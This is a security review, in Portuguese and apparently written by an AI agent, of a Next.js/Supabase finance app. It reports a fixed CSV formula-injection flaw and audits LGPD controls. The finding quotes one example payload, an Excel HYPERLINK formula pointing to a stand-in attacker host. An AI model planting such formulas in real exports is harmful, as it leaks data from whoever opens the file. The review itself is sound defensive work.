# Revisão de segurança (A4)

Revisão do diff completo desta branch contra `main` (app/ Next.js+Drizzle+
Supabase, parser/ FastAPI, supabase/migrations/). Metodologia: identificação
de vulnerabilidades + verificação individual de cada achado contra uma
checklist de falso-positivo, reportando só o que sobrou com confiança alta.

## Achado corrigido

**CSV/formula injection no export pro contador** (`R5.7`,
`app/src/app/api/export/route.ts`) — severidade média. O CSV gerado em
`/api/export` escapava aspas mas não neutralizava um valor começando com
`= + - @` (gatilho de fórmula no Excel/Sheets/LibreOffice). O campo
`descricao` de um lançamento importado vem do texto cru do extrato
(`parser/bancos/generico.py`, texto de terceiro — quem manda um Pix/TED
controla a memo/descrição que aparece no extrato), e esse valor ia sem
alteração pro CSV. Um terceiro malicioso poderia mandar um pagamento com
descrição tipo `=HYPERLINK("http://evil.example/leak","clique")`; ao
importar o extrato e depois exportar o CSV pro contador, o Excel do
contador executaria a fórmula ao abrir o arquivo.

Corrigido extraindo o escape pra `app/src/lib/relatorios/csv.ts`
(`escaparCampoCsv`), que agora prefixa `'` quando o valor começa com
`= + - @` ou tab/CR, antes do escape de aspas de sempre. 6 testes novos em
`tests/unit/export_csv.test.ts` cobrindo cada gatilho.

## Verificado e OK (sem achado)

- **SQL injection**: toda query Drizzle usa `eq()`/`and()`/`sql` com
  template tags parametrizados — nenhuma concatenação de string crua.
- **IDOR entre tenants**: toda server action que recebe um id de outra
  tabela (`entidadeId`, `contaBancariaId`, `pessoaId`, `categoriaId`,
  `lancamentoId`, `conciliacaoId`) rebusca esse id filtrado por
  `(tenantId, id)` antes de usar — padrão `getX(tenantId, id)` consistente
  em `entidades/actions.ts`, `lancamentos/actions.ts`, `importar/actions.ts`,
  `classificacao/actions.ts`, `conciliacao/actions.ts`, e em todo
  `db/queries/*.ts`.
- **Auth bypass**: `requireUsuario()` + `middleware.ts` cobrem toda rota
  exceto `/login`; `tenantId` só vem da sessão Supabase autenticada, nunca
  de input do cliente.
- **XSS**: nenhum `dangerouslySetInnerHTML`/`eval`; todo conteúdo do usuário
  passa por JSX puro (auto-escapado pelo React).
- **Injeção de código/deserialização insegura**: `parser/` só usa
  `pdfplumber`/regex em bytes recebidos — sem subprocess, eval ou parsing
  de XML.
- **Regex a partir de input não confiável** no motor de classificação
  (`engine.ts`, `new RegExp(regra.padraoDescricao, "i")`): o único caminho
  do app pra popular `padraoDescricao` passa por `normalizar()`, que remove
  tudo que não é `\w`/espaço — não sobra metacaractere de regex pra injetar.

## R6 — segurança/LGPD, requisito por requisito

### R6.1 (RLS) e R6.2 (criptografia em repouso) — proposta, não implementada

Nenhum dos dois foi mudado em código nesta rodada, de propósito: os dois só
dão pra resolver de verdade mudando `supabase/migrations/0001_schema_inicial.sql`
e/ou `app/src/db/schema.ts`, e o topo de `schema.ts` é explícito — "só o
dono do produto aprova mudança" nesse arquivo, porque ele espelha
`docs/SCHEMA.md` (congelado). Implementar sem esse aval seria o mesmo erro
que "só o A3 muda a coluna Status" existe pra evitar, só que no schema em
vez do requisito.

- **R6.1 (RLS)**: `supabase/migrations/0001_schema_inicial.sql` JÁ habilita
  RLS e cria uma policy `tenant_isolation` em toda tabela com `tenant_id`
  (linhas 244-277) — isso é real e funciona se algo acessar o Postgres via
  PostgREST/anon key. **Mas não é o que protege os dados no caminho real
  desta app**: a conexão Drizzle usa `DATABASE_URL` direto (ver comentário
  em `app/src/lib/auth.ts`), que **bypassa RLS inteiramente** — quem
  protege de verdade é o filtro explícito por `tenantId` em toda query, que
  foi auditado acima. A policy existe como cinto-de-segurança pra um canal
  de acesso que o app não usa hoje, não como a defesa primária.

  Proposta concreta, se o dono do produto quiser fechar isso de vez: trocar
  a role de conexão do Drizzle pra uma role Postgres sem `BYPASSRLS`
  (a conexão hoje provavelmente usa a role `postgres`, que é superuser e
  ignora RLS independente de qualquer policy), e envolver toda query numa
  transação que faz `SET LOCAL app.tenant_id = '<uuid>'` antes, com uma
  policy adicional usando `current_setting('app.tenant_id', true)`. Isso
  tornaria RLS a defesa primária de verdade — mas é um retrofit grande (toda
  função em `db/queries/*.ts` passaria a precisar rodar dentro de uma
  transação), arriscado o suficiente pra não fazer sem o dono do produto
  decidir que vale o trade-off.

- **R6.2 (criptografia em repouso)**: nenhuma coluna sensível é cifrada em
  aplicação; a única extensão instalada é `pgcrypto`, usada só pra
  `gen_random_uuid()`, não pra `pgp_sym_encrypt`. Depende inteiramente de
  criptografia de disco do provedor (Supabase gerenciado), que este
  repositório não controla nem documenta.

  Candidato óbvio a cifrar seria `documento` (CPF/CNPJ) em `entidades` e
  `contrapartes` — mas esse campo é usado em comparação exata de verdade
  (`findOrCreateContraparte` liga `entidadePropriaId` quando o documento
  bate, e há `unique (tenant_id, documento)` na migration): cifrar com uma
  cifra não-determinística quebra esse match; cifrar com determinística
  (ex. HMAC) enfraquece a proteção e ainda exige mudar constraint/índice —
  de novo, decisão de schema que não é minha pra tomar sozinho.

### R6.3 (política de armazenamento do PDF) — política = não guardar

O PDF enviado em `/importar` **nunca é persistido**: vai só em memória
(`Buffer`, em `app/src/lib/importacao/importar.ts`) pro parser, e é
descartado assim que os lançamentos são extraídos. Só `arquivo_nome` e
`arquivo_hash` (não o conteúdo) ficam em `importacoes`. Essa é a política:
minimização de dados — o app não guarda o que não precisa guardar. Se no
futuro o produto decidir guardar o PDF original (auditoria, reprocessamento
sem pedir o arquivo nova vez pro usuário), aí sim essa decisão precisa de
uma política de retenção e um lugar seguro pra guardar (ex. Supabase
Storage com RLS própria), documentada aqui antes de implementar.

### R6.4 (log de acesso) — implementado

`log_acesso` (tabela já existente no schema, sem nenhum gravador até agora)
passou a ser escrita de verdade via `app/src/lib/auditoria/log.ts`
(`registrarAcesso()`), chamada em: login (`login/actions.ts`), criar
lançamento manual, importar extrato, confirmar classificação, confirmar/
rejeitar conciliação, e export CSV (o ponto mais importante — dado saindo
do sistema). IP vem de `x-forwarded-for`/`x-real-ip` quando há um proxy na
frente. Nunca derruba a ação principal se falhar (best-effort, erro só vai
pro console). Validado ao vivo contra Postgres real: as 3 ações de teste
gravaram certinho, inclusive com IP `null` fora de um contexto de request
HTTP (esperado rodando via script).

### R6.5 (retenção e expurgo) — implementado só pra log_acesso

Política de retenção por tipo de dado:

- **Dado financeiro** (`lancamentos`, `importacoes`, `conciliacoes`,
  `regras_classificacao`, etc.): **nunca expurgado automaticamente**. Tem
  retenção legal/contábil (registro fiscal brasileiro geralmente exige
  guardar por anos) — expurgo automático aqui seria o tipo de "feature" que
  vira problema jurídico. Qualquer exclusão desses dados só acontece via
  R6.6 (pedido explícito de exclusão do titular), nunca por rotina de
  limpeza.
- **`log_acesso`**: retenção padrão de 180 dias (configurável). Depois
  disso não tem valor de auditoria que justifique guardar, e é PII (IP +
  usuário) — quanto menos tempo guardado, menor a superfície.

Implementado em `app/src/db/queries/auditoria.ts`
(`expurgarLogAcessoAntesDe`) + `app/scripts/expurgo-log-acesso.ts`
(script, `RETENCAO_DIAS` configurável por env var, pensado pra rodar via
cron — este app não tem scheduler próprio). Validado ao vivo: com
`RETENCAO_DIAS=180` nada antigo o suficiente é apagado; forçando o cutoff
pra "agora", as linhas de teste foram apagadas corretamente.

### R6.6 (consentimento + direito de exclusão) — processo documentado + script

**Consentimento**: como o cadastro é fechado (`enable_signup = false`,
só 2 usuários, provisionados manualmente via `supabase/seed.sql`), não tem
um fluxo de "aceitar termos" de autoatendimento pra construir. O processo
é operacional: antes de provisionar o acesso de alguém, o dono do produto
explica o que o sistema guarda (todo o escopo de `docs/SCHEMA.md`) e como
(este documento) e só então cria o usuário. Guardar esse consentimento de
forma estruturada (ex. `aceito_em timestamptz` em `usuarios`) exigiria
mudar o schema — mesma trava de R6.1/R6.2, fica documentado aqui como
próximo passo caso o dono do produto queira formalizar.

**Direito de exclusão**: implementado como script administrativo, não
botão self-service — exclusão é irreversível e destrutiva o suficiente pra
não expor na UI (risco de clique acidental ou de alguém com a sessão
comprometida apagar tudo). `app/src/db/queries/exclusao.ts`
(`contarDadosTenant` pra dry-run, `excluirDadosTenant` transacional,
apagando em ordem que respeita toda FK da migration — nenhuma tabela tem
`ON DELETE CASCADE`) + `app/scripts/excluir-dados-tenant.ts` (exige
`--confirmar` explícito; sem ele só mostra a contagem). NÃO apaga a conta
em `auth.users` (Supabase Auth) — isso fica pra uma chamada separada
(`supabase.auth.admin.deleteUser`, documentada no cabeçalho do script),
fora do alcance de uma transação Postgres comum. Validado ao vivo contra
Postgres real: dry-run não apaga nada, `--confirmar` apaga as 6 linhas de
teste em cascata manual sem violar nenhuma FK, e a linha correspondente em
`auth.users` (stub) continua intacta como esperado.

Nenhuma mudança de Status em `docs/REQUISITOS.md` foi feita a partir deste
documento — essa coluna é exclusiva do A3 (ver topo do arquivo).
